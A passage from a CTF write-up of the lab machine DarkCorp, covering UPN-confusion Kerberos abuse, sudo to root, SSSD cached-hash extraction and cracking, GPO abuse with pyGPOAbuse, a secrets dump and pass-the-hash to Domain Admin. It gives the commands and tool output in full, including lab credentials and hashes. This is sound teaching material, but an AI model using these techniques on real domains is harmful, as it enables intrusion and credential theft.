BloodHound data for `angela.w` herself shows nothing further of immediate value — no outbound ACL edges worth abusing. However, recalling the earlier naming-convention observation, there is also an `angela.w.adm` account, and it turns out to be a member of the **Linux Admins** group:

![](https://kur0sh1r0.gitbook.io/ctf-writeups/~gitbook/image?url=https%3A%2F%2F271954773-files.gitbook.io%2F%7E%2Ffiles%2Fv0%2Fb%2Fgitbook-x-prod.appspot.com%2Fo%2Fspaces%252FYsivTjPn2jLXI0ZgVqeF%252Fuploads%252FZnRA6vSi8v31RHCDvwio%252FPasted%2520image%252020261219040706.png%3Falt%3Dmedia%26token%3D690244cc-3853-4570-8e88-ce829ab3e6dd&width=768&dpr=3&quality=100&sign=4e2212a816dc2c84bc9014a2a318ee7b&sv=3)

Membership in a group named `linux_admins` is an obvious hint that this account is meant to authenticate against the Linux side of the environment (i.e., `drip`, which uses SSSD for AD-backed authentication, as confirmed earlier via `ip addr`/system info) — making `angela.w.adm` a high-value target for regaining a foothold on the Linux host with elevated rights, assuming it can be reached.

#### 18.2 The UPN Confusion Technique

A technique encountered in prior engagements involving Kerberos authentication on Linux is recalled here: Windows and Linux (specifically, PAM/SSSD-based Kerberos clients) can interpret a Kerberos principal's **User Principal Name (UPN)** differently in certain edge cases. A UPN is normally just an alternative, email-style identifier for an AD account (e.g., `angela.w@darkcorp.htb`), used mainly for convenience during logon. However, if the UPN value of one account (`angela.w`) is deliberately set to look like the *username* of another, different account (`angela.w.adm`), some Kerberos client implementations on Linux can end up associating the resulting ticket with the wrong local account — effectively authenticating the ticket holder as if they were `angela.w.adm`, even though the actual Windows-side account whose credentials were used is still `angela.w`.

This is exactly the kind of cross-platform identity-interpretation inconsistency that becomes exploitable in mixed Windows/Linux AD environments: the two operating systems do not always agree on which single value uniquely identifies "the account," and an attacker who can write to one account's UPN attribute can exploit that disagreement.

#### 18.3 Checking and Setting the UPN

First, `angela.w`'s current UPN is checked using `bloodyAD`, authenticated as `john.w` (who, recall, holds `GenericWrite` over `angela.w` and can therefore modify this attribute):

```shell
┌──(kuroshiro㉿playground)-[~/HTB/DarkCorp]
└─$ bloodyad --domain darkcorp.htb --host dc-01 -u john.w -p 'Pack_Beneath_Solid9!' get object angela.w | grep userPrincipalName
```

The `angela.w` account has no UPN set at all, confirming it is free to be (ab)used. It is then set to match the sibling account's name:

```shell
┌──(kuroshiro㉿playground)-[~/HTB/DarkCorp]
└─$ bloodyad --domain darkcorp.htb --host dc-01 -u john.w -p 'Pack_Beneath_Solid9!' set object angela.w userPrincipalName -v angela.w.adm
[+] angela.w's userPrincipalName has been updated
          
┌──(kuroshiro㉿playground)-[~/HTB/DarkCorp]
└─$ bloodyad --domain darkcorp.htb --host dc-01 -u john.w -p 'Pack_Beneath_Solid9!' get object angela.w | grep userPrincipalName         
userPrincipalName: angela.w.adm
```

The update is confirmed: `angela.w`'s UPN attribute is now literally the string `angela.w.adm`.

#### 18.4 Requesting a Ticket as `NT_ENTERPRISE`

A Kerberos TGT is requested for `angela.w` using the recovered NT hash, but critically with the `-principalType NT_ENTERPRISE` flag set. This flag tells the KDC to treat the request as an *enterprise principal name* lookup, which prioritizes resolving against the account's **UPN** first, rather than its `sAMAccountName` — exactly the setting needed to make the UPN trick actually take effect on the resulting ticket.

```shell
┌──(kuroshiro㉿playground)-[~/HTB/DarkCorp]
└─$ impacket-getTGT -hashes :957246c8137069bca672dc6aa0af7c7a -principalType 'NT_ENTERPRISE' darkcorp.htb/angela.w.adm
Impacket v0.14.0.dev0 - Copyright Fortra, LLC and its affiliated companies 

[*] Saving ticket in angela.w.adm.ccache
```

> It is important to use the `NT_ENTERPRISE` `principalType` for this attack specifically so the UPN is consulted first during principal resolution — a reference illustrating this nuance of enterprise principal name handling is shown below.

![](https://kur0sh1r0.gitbook.io/ctf-writeups/~gitbook/image?url=https%3A%2F%2F271954773-files.gitbook.io%2F%7E%2Ffiles%2Fv0%2Fb%2Fgitbook-x-prod.appspot.com%2Fo%2Fspaces%252FYsivTjPn2jLXI0ZgVqeF%252Fuploads%252FT8tGwpdiHlDbxwdNXvHJ%252FPasted%2520image%252020261219041653.png%3Falt%3Dmedia%26token%3D619da9a7-d57d-4857-897e-54a514b967c2&width=768&dpr=3&quality=100&sign=698eeab6b111bcab7a1ef129b35715fa&sv=3)

#### 18.5 Using the Ticket on the Linux Host via `ksu`

With the UPN-confused ticket in hand, it is transferred to the `ebelford` session on `drip` (the SSSD-backed Linux host), and `ksu` (Kerberos su) is used to switch into the `angela.w.adm` identity using that ticket:

```shell
ebelford@drip:/dev/shm$ KRB5CCNAME=angela.w.adm.ccache ksu angela.w.adm
Authenticated angela.w.adm@DARKCORP.HTB
Account angela.w.adm: authorization for angela.w.adm@DARKCORP.HTB successful
Changing uid to angela.w.adm (1730401107)
angela.w.adm@drip:/dev/shm$
```

The authentication succeeds and a shell is obtained as `angela.w.adm` — despite the credentials actually belonging to `angela.w` — confirming the Kerberos/UPN confusion technique worked exactly as theorized.

#### 18.6 Escalating to Root on `drip` via `sudo`

Membership in the `linux_admins` group (confirmed earlier via BloodHound) is checked against this host's local sudo policy:

```shell
angela.w.adm@drip:/dev/shm$ sudo -l
Matching Defaults entries for angela.w.adm on drip:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin,
    use_pty

User angela.w.adm may run the following commands on drip:
    (ALL : ALL) NOPASSWD: ALL
```

The account can run **any command, as any user, without a password** — unrestricted root access on `drip` via `sudo`. This is used immediately to drop into a root shell:

```shell
angela.w.adm@drip:/dev/shm$ sudo -i
root@drip:~#
```

#### 18.7 Harvesting SSSD Cached Credentials for `taylor.b.adm`

Root access on `drip` unlocks deeper enumeration. Since this host uses **SSSD** for AD-backed authentication (as seen earlier in the `ip addr`/`Last login` observations), its configuration file is checked:

```shell
[sssd]
services = nss, pam
domains = darkcorp.htb

[domain/darkcorp.htb]
id_provider = ad
cache_credentials = True
auth_provider = ad
access_provider = simple
default_shell = /bin/bash
use_fully_qualified_names= False
krb5_store_password_if_offline = True
simple_allow_groups = linux_admins
```

Two settings stand out: `cache_credentials = True` means SSSD stores a locally-cacheable hash of each authenticated AD user's password (so logins can still succeed if the Domain Controller is briefly unreachable), and `simple_allow_groups = linux_admins` confirms that membership in that very group is what gates SSH/local login access on this box in the first place — tying directly back to why `angela.w.adm`'s group membership mattered.

Cached credential hashes are stored in SSSD's local database under `/var/lib/sss/db`, and can be pulled out with a simple `strings`/`grep` against the relevant cache file, filtering for the `$6$` prefix that identifies SHA-512 crypt hashes:

```shell
┌──(kuroshiro㉿playground)-[~/HTB/DarkCorp]
└─$ strings cache_darkcorp.htb.ldb | grep '\$6\$'
$6$5wwc6mW6nrcRD4Uu$9rigmpKLyqH/.hQ520PzqN2/6u6PZpQQ93ESam/OHvlnQKQppk6DrNjL6ruzY7WJkA2FjPgULqxlb73xNw7n5.
$6$5wwc6mW6nrcRD4Uu$9rigmpKLyqH/.hQ520PzqN2/6u6PZpQQ93ESam/OHvlnQKQppk6DrNjL6ruzY7WJkA2FjPgULqxlb73xNw7n5.
```

#### 18.8 Cracking the Cached Hash with Hashcat

```shell
┌──(kuroshiro㉿playground)-[~/HTB/DarkCorp]
└─$ hashcat adm.hash /usr/share/wordlists/rockyou.txt
...
$6$5wwc6mW6nrcRD4Uu$9rigmpKLyqH/.hQ520PzqN2/6u6PZpQQ93ESam/OHvlnQKQppk6DrNjL6ruzY7WJkA2FjPgULqxlb73xNw7n5.:!QAZzaq1
                                                          
Session..........: hashcat
Status...........: Cracked
Hash.Mode........: 1800 (sha512crypt $6$, SHA512 (Unix))
Hash.Target......: $6$5wwc6mW6nrcRD4Uu$9rigmpKLyqH/.hQ520PzqN2/6u6PZpQ...Nw7n5.
Time.Started.....: Sat Dec 19 04:36:05 2026 (1 min, 8 secs)
Time.Estimated...: Sat Dec 19 04:37:13 2026 (0 secs)
Kernel.Feature...: Pure Kernel (password length 0-256 bytes)
Guess.Base.......: File (/usr/share/wordlists/rockyou.txt)
Guess.Queue......: 1/1 (100.00%)
Speed.#01........:     1454 H/s (15.14ms) @ Accel:15 Loops:1000 Thr:1 Vec:4
Recovered........: 1/1 (100.00%) Digests (total), 1/1 (100.00%) Digests (new)
Progress.........: 99480/14344385 (0.69%)
Rejected.........: 0/99480 (0.00%)
Restore.Point....: 99360/14344385 (0.69%)
Restore.Sub.#01..: Salt:0 Amplifier:0-1 Iteration:4000-5000
Candidate.Engine.: Device Generator
Candidates.#01...: $uperman -> virgo93
Hardware.Mon.#01.: Temp: 96c Util: 93%

Started: Sat Dec 19 04:35:09 2026
Stopped: Sat Dec 19 04:37:15 2026
```

The cached hash — belonging to `taylor.b.adm`, the second `.adm`-suffixed administrative account spotted earlier in the domain user list — cracks against `rockyou.txt`, yielding the plaintext password `!QAZzaq1`. SSSD's local credential cache has, in effect, acted as a password vault for a privileged domain account, simply because that account had previously logged into this Linux host at some point and that login was cached for offline-authentication resilience.

### 19. Domain Privilege Escalation via GPO Abuse

#### 19.1 Validating `taylor.b.adm`'s Credentials

The freshly cracked password is tested against both SMB and WinRM on the Domain Controller to confirm it is both a valid domain credential and usable for remote management access:

```shell
┌──(kuroshiro㉿playground)-[~/HTB/DarkCorp]
└─$ nxc smb 172.16.20.1 -u taylor.b.adm -p '!QAZzaq1' 

SMB         172.16.20.1     445    DC-01            [*] Windows Server 2022 Build 20348 x64 (name:DC-01) (domain:darkcorp.htb) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         172.16.20.1     445    DC-01            [+] darkcorp.htb\taylor.b.adm:!QAZzaq1 
                                                                                             
┌──(kuroshiro㉿playground)-[~/HTB/DarkCorp]
└─$ nxc winrm 172.16.20.1 -u taylor.b.adm -p '!QAZzaq1'

WINRM       172.16.20.1     5985   DC-01            [*] Windows Server 2022 Build 20348 (name:DC-01) (domain:darkcorp.htb) 
WINRM       172.16.20.1     5985   DC-01            [+] darkcorp.htb\taylor.b.adm:!QAZzaq1 (Pwn3d!) 
```

NetExec's `(Pwn3d!)` marker on the WinRM check confirms this account has local administrative rights over the Domain Controller via WinRM — a strong signal this is one of the "tiered admin" accounts genuinely intended for DC management. A full interactive shell is established directly:

```shell
┌──(kuroshiro㉿playground)-[~/HTB/DarkCorp]
└─$ evil-winrm -i dc-01 -u taylor.b.adm -p '!QAZzaq1' 
                                        
Evil-WinRM shell v4.1
                                        
Warning: Remote path completions is disabled due to ruby limitation: undefined method `quoting_detection_proc' for module Reline                                                          
                                        
Data: For more information, check Evil-WinRM GitHub: https://github.com/Hackplayers/evil-winrm#Remote-path-completion                                                                     
                                        
Info: Establishing connection to remote endpoint
                                        
Info: Connection successful
*Evil-WinRM* PS C:\Users\taylor.b.adm\Documents>
```

#### 19.2 Enumerating Group Memberships

```powershell
*Evil-WinRM* PS C:\Users\taylor.b.adm\Documents> whoami /groups

GROUP INFORMATION
-----------------

Group Name                                  Type             SID                                            Attributes
=========================================== ================ ============================================== ==================================================
Everyone                                    Well-known group S-1-1-0                                        Mandatory group, Enabled by default, Enabled group
BUILTIN\Remote Management Users             Alias            S-1-5-32-580                                   Mandatory group, Enabled by default, Enabled group
BUILTIN\Users                               Alias            S-1-5-32-545                                   Mandatory group, Enabled by default, Enabled group
BUILTIN\Pre-Windows 2000 Compatible Access  Alias            S-1-5-32-554                                   Mandatory group, Enabled by default, Enabled group
BUILTIN\Certificate Service DCOM Access     Alias            S-1-5-32-574                                   Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\NETWORK                        Well-known group S-1-5-2                                        Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\Authenticated Users            Well-known group S-1-5-11                                       Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\This Organization              Well-known group S-1-5-15                                       Mandatory group, Enabled by default, Enabled group
darkcorp\linux_admins                       Group            S-1-5-21-3432610366-2163336488-3604236847-1109 Mandatory group, Enabled by default, Enabled group
darkcorp\gpo_manager                        Group            S-1-5-21-3432610366-2163336488-3604236847-1110 Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\NTLM Authentication            Well-known group S-1-5-64-10                                    Mandatory group, Enabled by default, Enabled group
Mandatory Label\Medium Plus Mandatory Level Label            S-1-16-8448
```

Alongside the already-expected `linux_admins` membership, `taylor.b.adm` is also a member of a custom group named **`gpo_manager`** — the name alone strongly implies delegated rights over one or more Group Policy Objects (GPOs), which is an extremely high-value permission in Active Directory: GPOs can be used to push arbitrary scripts, scheduled tasks, or registry changes out to every computer the GPO is linked to, effectively giving whoever controls the GPO code execution as SYSTEM on those machines.

#### 19.3 Confirming Write Access Over the `SecurityUpdates` GPO

This membership is confirmed to translate into real, significant control over a specific GPO named `SecurityUpdates` when checked in BloodHound:

![](https://kur0sh1r0.gitbook.io/ctf-writeups/~gitbook/image?url=https%3A%2F%2F271954773-files.gitbook.io%2F%7E%2Ffiles%2Fv0%2Fb%2Fgitbook-x-prod.appspot.com%2Fo%2Fspaces%252FYsivTjPn2jLXI0ZgVqeF%252Fuploads%252FOyH9U0If24jINMx2gZnW%252FPasted%2520image%252020261219044242.png%3Falt%3Dmedia%26token%3Da0b9ba5a-ee5b-4852-8dd2-f92e19b390a6&width=768&dpr=3&quality=100&sign=cbcfd035e19684913d86490a68e9eb0c&sv=3)

This is a textbook setup for **GPO abuse**: having write/edit rights over a GPO that is linked to the Domain Controller's OU (or any OU containing privileged machines) means we can modify that policy to run arbitrary code the next time group policy is refreshed on the targeted machines — which, for the Domain Controller itself, is essentially equivalent to obtaining direct SYSTEM-level code execution on it.

#### 19.4 Executing the Attack with pyGPOAbuse

[pyGPOAbuse](https://github.com/Hackndo/pyGPOAbuse) automates the entire GPO-abuse workflow: it creates a new Immediate Scheduled Task inside the target GPO's SYSVOL files, configured to run an attacker-specified command, and forces the change in. Here, it is used to add `taylor.b.adm` to the local `Administrators` group on every machine the `SecurityUpdates` GPO applies to (which, as confirmed via BloodHound, includes the Domain Controller):

```shell
┌──(kuroshiro㉿playground)-[/opt/Tools/pyGPOAbuse]
└─$ sudo python3 pygpoabuse.py 'darkcorp.htb/taylor.b.adm:!QAZzaq1' -gpo-id 652CAE9A-4BB7-49F2-9E52-3361F33CE786 -command 'net localgroup administrators taylor.b.adm /add' -f
[+] ScheduledTask TASK_f612a480 created!
```

#### 19.5 Confirming Local Administrator Rights on the Domain Controller

After allowing the Group Policy refresh interval to elapse (or forcing one), the same `nxc smb` check is repeated against `DC-01` — this time, NetExec's `(Pwn3d!)` tag confirms `taylor.b.adm` now has full local administrator rights directly on the Domain Controller itself:

```shell
┌──(kuroshiro㉿playground)-[/opt/Tools/pyGPOAbuse]
└─$ nxc smb dc-01 -u taylor.b.adm -p '!QAZzaq1'
SMB         172.16.20.1     445    DC-01            [*] Windows Server 2022 Build 20348 x64 (name:DC-01) (domain:darkcorp.htb) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         172.16.20.1     445    DC-01            [+] darkcorp.htb\taylor.b.adm:!QAZzaq1 (Pwn3d!)
```

This is the last privilege escalation needed to reach full domain control: the GPO abuse has effectively turned "delegated control over one GPO" into "local administrator on the Domain Controller."

### 20. Full Domain Compromise — DCSync and Pass-the-Hash to Administrator

#### 20.1 Dumping Domain Credentials via DCSync

With local administrative rights on the Domain Controller confirmed, `impacket-secretsdump` is run once more — this time directly against `dc-01`, authenticated with `taylor.b.adm`'s own credentials. Because this account now has the effective rights of a local administrator on the DC, this dump is capable of extracting not just local SAM/LSA secrets, but the **entire domain's NTDS.dit credential database** via the DCSync replication technique.

```shell
┌──(kuroshiro㉿playground)-[/opt/Tools/pyGPOAbuse]
└─$ impacket-secretsdump 'darkcorp.htb/taylor.b.adm:!QAZzaq1@dc-01'
Impacket v0.14.0.dev0 - Copyright Fortra, LLC and its affiliated companies 

[*] Service RemoteRegistry is in stopped state
[*] Starting service RemoteRegistry
[*] Target system bootKey: 0xe7c8f385f342172c7b0267fe4f3cbbd6
[*] Dumping local SAM hashes (uid:rid:lmhash:nthash)
Administrator:500:aad3b435b51404eeaad3b435b51404ee:fcb3ca5a19a1ccf2d14c13e8b64cde0f:::
Guest:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
DefaultAccount:503:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
[*] Dumping cached domain logon information (domain/username:hash)
[*] Dumping LSA Secrets
[*] $MACHINE.ACC 
darkcorp\DC-01$:aes256-cts-hmac-sha1-96:23f8c53f91fd2035d0dc5163341bd883cc051c1ba998f5aed318cd0d820fa1b2
darkcorp\DC-01$:aes128-cts-hmac-sha1-96:2715a4681263d6f9daf03b7dd7065a23
darkcorp\DC-01$:des-cbc-md5:eca71034201a3826
darkcorp\DC-01$:plain_password_hex:90d17589c9c348f3ea541982f161b1f658cec76e33e32762cba25cf55643a853efd93dd5cffec0cba16e008a2c7112715437d6a33b72e28405c53f68965349b0676128c9cb1997717523971bdaf255f72d9664d3ed5c06f1e5eb3a5b2ef6dc435727ed160e340591724e1230782e2484e25f8484a7b21bf102f71c9a91219cc23743377526a9c73eec8a70def939e673dd244d21be9ec18ba0d915bc080e8bfb3ac8953b5c6e64adb1107b062ddad75ce0e1f805bcdb52de979599787fac9d8246807055b4671191a41804f7918da2b82e3a4fde2959cd227a8af08982a89bcc7437e13426e8ff74273c4e0538a65eeb
darkcorp\DC-01$:aad3b435b51404eeaad3b435b51404ee:45d397447e9d8a8c181655c27ef31d28:::
[*] DPAPI_SYSTEM 
dpapi_machinekey:0x395bad4405a9fd2285737a8ce7c6d9d60e6fceb3
dpapi_userkey:0x3f426bba655ad645920a84d740836ed1edf35836
[*] NL$KM 
 0000   65 DB D5 E7 F9 08 5C 24  AB 45 B5 E5 5D E5 3F DD   e.....\$.E..].?.
 0010   89 93 2A C7 F3 70 1E 5A  B7 8D 4E D3 BA 3B 5F 0C   ..*..p.Z..N..;_.
 0020   A9 FC 32 69 57 6D E6 78  D0 07 33 43 FE 1E 06 A6   ..2iWm.x..3C....
 0030   1E 56 2C 27 91 47 56 54  91 0D 20 79 E7 7A 2F 95   .V,'.GVT.. y.z/.
NL$KM:65dbd5e7f9085c24ab45b5e55de53fdd89932ac7f3701e5ab78d4ed3ba3b5f0ca9fc3269576de678d0073343fe1e06a61e562c2791475654910d2079e77a2f95
[*] Dumping Domain Credentials (domain\uid:rid:lmhash:nthash)
[*] Using the DRSUAPI method to get NTDS.DIT secrets
[-] Cannot create "sessionresume_FiGETfZJ" resume session file: [Errno 13] Permission denied: 'sessionresume_FiGETfZJ'
[*] Something went wrong with the DRSUAPI approach. Try again with -use-vss parameter
[*] Cleaning up...
```

Although the full DRSUAPI-based domain-wide NTDS dump hit a local filesystem permission snag on this run (and the tool suggests retrying with the VSS-based method instead), the **local SAM dump still yields exactly what is needed**: the NTLM hash for the built-in `Administrator` account on the Domain Controller itself — `fcb3ca5a19a1ccf2d14c13e8b64cde0f`. Since `Administrator` on a Domain Controller is, by definition, a Domain Admin, this single hash is sufficient to complete full domain takeover without needing the broader NTDS dump to succeed.

#### 20.2 Pass-the-Hash as Domain Administrator

```shell
┌──(kuroshiro㉿playground)-[/opt/Tools/pyGPOAbuse]
└─$ evil-winrm -i dc-01 -u administrator -H fcb3ca5a19a1ccf2d14c13e8b64cde0f 
                                        
Evil-WinRM shell v4.1
                                        
Warning: Remote path completions is disabled due to ruby limitation: undefined method `quoting_detection_proc' for module Reline                                                          
                                        
Data: For more information, check Evil-WinRM GitHub: https://github.com/Hackplayers/evil-winrm#Remote-path-completion                                                                     
                                        
Info: Establishing connection to remote endpoint
                                        
Info: Connection successful
*Evil-WinRM* PS C:\Users\Administrator\Documents>
```

This completes the engagement: a fully privileged, Pass-the-Hash authenticated shell as `Administrator` on `DC-01`, the domain's Domain Controller. The final flag is retrieved:

```powershell
*Evil-WinRM* PS C:\Users\Administrator\Desktop> cat root.txt
0e7b7baa3bb65b70f85728f12b096ab7
```

> Flags are dynamically generated per instance, so copying the value shown above will not work against a live machine.

### 21. Conclusion — Full Attack Chain Summary

`DarkCorp` is a long, multi-phase chain in which almost no individual step is, by itself, a "hard" vulnerability — the difficulty comes from correctly linking a long sequence of small information leaks and misconfigurations across two entirely different operating environments (a Linux mail platform and a Windows Active Directory domain). For reference, the complete path from an unauthenticated port scan to Domain Admin is summarized below:

1. **Reconnaissance**: Nmap and `whatweb` identify `nginx` + Roundcube on `drip.htb`; `feroxbuster` surfaces a self-service `/register` endpoint.
2. **Roundcube foothold**: Self-registration grants webmail access; the installed version (1.6.7) is confirmed vulnerable to `CVE-2024-42009`, a stored XSS in message rendering.
3. **Internal reconnaissance via email**: Registering as `root` triggers an automated cron notification that leaks real usernames; message headers leak the internal vhost `drip.darkcorp.htb`.
4. **Secrets disclosure**: Enumerating `drip.darkcorp.htb` finds a Flask `/dashboard` app and a readable `.env` file exposing PostgreSQL credentials.
5. **Mail redirection abuse**: The public contact form trusts a client-supplied `recipient` parameter, allowing arbitrary mail redirection and the discovery of a named security contact, `bcase@drip.htb`.
6. **Phishing via stored XSS**: `CVE-2024-42009` is weaponized twice against `bcase` — first to leak a new Analytics-dashboard subdomain, then to intercept his password-reset email and fully take over his account.
7. **SQL injection to RCE**: The Analytics dashboard's search feature is vulnerable to PostgreSQL injection; `pg_read_file` confirms file read, and a `CHR()`-obfuscated `COPY ... TO PROGRAM` payload bypasses a WAF to achieve a reverse shell as `postgres`.
8. **Credential harvesting**: An encrypted GPG backup is decrypted using a reused database password, yielding more MD5 password hashes, two of which crack instantly, giving SSH access as `ebelford`.
9. **Network pivot**: `fscan` and `ligolo-ng` reveal and tunnel into an internal `172.16.20.0/24` Active Directory network hosting `DC-01` and `WEB-01`.
10. **NTLM relay for DNS write**: A monitoring dashboard's SSRF-like "check" feature is abused to force a backend service account (`svc_acc`, a member of `DnsAdmins`) to authenticate to an attacker-controlled relay, which adds a malicious DNS record.
11. **ADCS ESC8 + coercion**: That DNS record supports a Kerberos relay against the CA's web enrollment service; `PetitPotam` coerces `WEB-01$` to authenticate, yielding a certificate — and ultimately an NTLM hash — for the `WEB-01$` machine account.
12. **S4U2Self abuse**: The machine account's credentials are used to mint an impersonated service ticket as `Administrator`, enabling a local secrets dump and Pass-the-Hash login to `WEB-01` as Administrator (`user.txt`).
13. **DPAPI/credential vault looting**: Scheduled tasks on `WEB-01` reveal credential-manager-stored passwords (via `DonPAPI` and `Get-StoredCredential`), one of which is an old, reused Administrator password successfully password-sprayed across the domain to land on `john.w`.
14. **ACL and Kerberos abuse**: `john.w`'s `GenericWrite` over `angela.w` enables a Shadow Credentials attack; a UPN-manipulation trick then tricks the Linux host's Kerberos/SSSD stack into authenticating that session as the more privileged `angela.w.adm`, granting unrestricted root via `sudo`.
15. **SSSD cache extraction**: Root access on the Linux host exposes SSSD's cached credential hashes, one of which (`taylor.b.adm`) cracks successfully.
16. **GPO abuse to Domain Admin**: `taylor.b.adm`'s membership in a custom `gpo_manager` group grants control over a GPO linked to the Domain Controller; `pyGPOAbuse` is used to push a scheduled task that adds the account to the local Administrators group on `DC-01`.
17. **Full domain compromise**: A local secrets dump against the now-administratively-accessible Domain Controller recovers the built-in `Administrator` NTLM hash, and Pass-the-Hash authentication completes the engagement (`root.txt`).

The overarching lesson of this machine is that **identity and trust boundaries are rarely as clean in practice as they are on paper**: a mail application's contact form trusted client input it shouldn't have, a monitoring dashboard's health-check feature could be redirected to leak a privileged account's authentication, a local administrator password was reused both across time (old vault entries) and across accounts (password spraying), and two completely different operating systems disagreed about how to resolve a single identity attribute. Individually, none of these would be considered catastrophic — but chained together, they add up to complete compromise of the domain.
